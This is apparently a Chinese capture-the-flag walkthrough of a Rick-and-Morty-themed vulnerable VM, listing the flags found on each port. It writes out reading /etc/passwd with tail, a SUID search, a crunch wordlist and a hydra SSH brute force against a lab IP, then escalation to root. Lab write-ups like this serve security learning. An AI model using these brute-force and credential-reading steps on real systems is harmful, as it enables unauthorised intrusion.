# info靶场下

**21ftp，匿名用户登录flag**

FLAG{Whoa this is unexpected} - 10 Points

22 ssh？

80

passwd FLAG{Yeah d- just don't do it.} - 10 Points

morty 密码 winter？

9090 https

FLAG **{There is no Zeus, in your face!} - 10 Points**

13337flag1 10

60000

## shell

**查看**`**/etc/passwd**`**，除了cat，还有head，tail等方式查看，这里cat被禁，使用tail**

```
tail /etc/passwd
rpc:x:32:32:Rpcbind Daemon:/var/lib/rpcbind:/sbin/nologin
abrt:x:173:173::/etc/abrt:/sbin/nologin
cockpit-ws:x:996:994:User for cockpit-ws:/:/sbin/nologin
rpcuser:x:29:29:RPC Service User:/var/lib/nfs:/sbin/nologin
chrony:x:995:993::/var/lib/chrony:/sbin/nologin
tcpdump:x:72:72::/:/sbin/nologin
RickSanchez:x:1000:1000::/home/RickSanchez:/bin/bash
Morty:x:1001:1001::/home/Morty:/bin/bash
Summer:x:1002:1002::/home/Summer:/bin/bash
apache:x:48:48:Apache:/usr/share/httpd:/sbin/nologin
```

看到summer，联想到之前密码的phtml文件中的winter密码，进行ssh登录

`find / -perm -u=s -type f 2>/dev/null`查找有s位权限的命令，发现没有，大概不能使用suid提权，关注对比以下命令

![](../../assets/1784686470070-5073b190-64c9-4c53-b97-e708a55a.png)

summer下

FLAG{Get off the high road Summer!} - 10 Points

![](../../assets/1784684994557-04e6f781-fdfa-4f35-971-39924751.png)

两个文件

jpg中有解压密码 Meeseek，解压得到flag 20分

`FLAG: {131333} - 20 Points`

R下有两个文件

safe命令没有权限执行，那就下载到本地执行

`./safe 131333`

得到flag `FLAG{And Awwwaaaaayyyy we Go!} - 20 Points`

`nl` 显示所有内容，有序号

生成字典

`crunch -t`

`@插入小写字母`，`,大写字母``%数字``^会插入符号`

`,%乐队名` `>>写入文件` The Flesh Curtains

`crunch 5 5 -t ,%The > pass.txt`

`crunch 7 7 -t ,%Flesh>>pass.txt`

`crunch 10 10 -t ,%Curtains>>pass.txt`

爆破得到密码`P7Curtains` `hydra -l RickSanchez -P pass.txt ssh://192.168.164.161:22222`

找flag

登录rick账户，sudo切换到root

`find / -name "FLAG*"`

`FLAG: {Ionic Defibrillator} - 30 points`

最后十分在60000端口，用`nc ip 端口`

`FLAG{Flip the pickle Morty!} - 10 Points`
